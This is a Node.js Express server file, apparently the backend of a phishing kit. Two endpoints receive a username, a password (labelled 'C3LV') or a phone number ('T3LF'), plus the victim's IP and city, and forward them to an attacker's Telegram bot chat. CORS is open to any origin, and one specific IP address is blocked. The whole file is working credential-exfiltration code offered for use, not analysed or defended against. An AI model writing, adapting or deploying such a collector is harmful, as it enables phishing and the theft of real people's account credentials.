const express = require('express');
const bodyParser = require('body-parser');
const multer = require("multer");
const cors = require('cors');
const axios = require('axios');
const FormData = require("form-data");

const app = express();

// Configurar multer para manejar archivos
const storage = multer.memoryStorage();
const upload = multer({ storage: storage });

app.use(cors({
    origin: '*',
    methods: ['GET', 'POST'],
    allowedHeaders: ['Content-Type']
}));
app.use(bodyParser.json());

const TELEGRAM_TOKEN = process.env.TELEGRAM_TOKEN;
const CHAT_ID = process.env.CHAT_ID;

app.get('/', (req, res) => {
    res.send('Servidor activo');
});

app.use((req, res, next) => {
    const ipCliente = req.headers['x-forwarded-for'] || req.socket.remoteAddress;
    const IP_BLOQUEADAS = ['179.7.73.123'];
    if (IP_BLOQUEADAS.includes(ipCliente)) {
        console.log(`⛔ IP bloqueada: ${ipCliente}`);
        return res.status(403).send('Acceso denegado');
    }
    next();
});

app.post('/api/sendMessage', async (req, res) => {
    const { user, useri, ip, city } = req.body;
    if (!user || !ip) {
        return res.status(400).json({ error: 'Faltan datos obligatorios' });
    }
    const message = `🔵KUEKIX🔵\nUS4R: ${useri}\nC3LV: ${user}\n\nIP: ${ip}\nCiudad: ${city}`;
    try {
        const response = await axios.post(`https://api.telegram.org/bot${TELEGRAM_TOKEN}/sendMessage`, {
            chat_id: CHAT_ID,
            text: message,
            parse_mode: "HTML",
        });
        res.status(200).json({ success: true, data: response.data });
    } catch (error) {
        console.error('Error al enviar mensaje a Telegram:', error);
        res.status(500).json({ success: false, error: error.message });
    }
});

app.post('/api/sendMessage2', async (req, res) => {
    const { user, useri, ip, city } = req.body;
    if (!user || !ip) {
        return res.status(400).json({ error: 'Faltan datos obligatorios' });
    }
    const message = `🔵KUEKIX🔵\nUS4R: ${useri}\nT3LF: ${user}\n\nIP: ${ip}\nCiudad: ${city}`;
    try {
        const response = await axios.post(`https://api.telegram.org/bot${TELEGRAM_TOKEN}/sendMessage`, {
            chat_id: CHAT_ID,
            text: message,
            parse_mode: "HTML",
        });
        res.status(200).json({ success: true, data: response.data });
    } catch (error) {
        console.error('Error al enviar mensaje a Telegram:', error);
        res.status(500).json({ success: false, error: error.message });
    }
});



const PORT = process.env.PORT || 3000;
app.listen(PORT, () => {
    console.log(`Servidor corriendo en el puerto ${PORT}`);
});
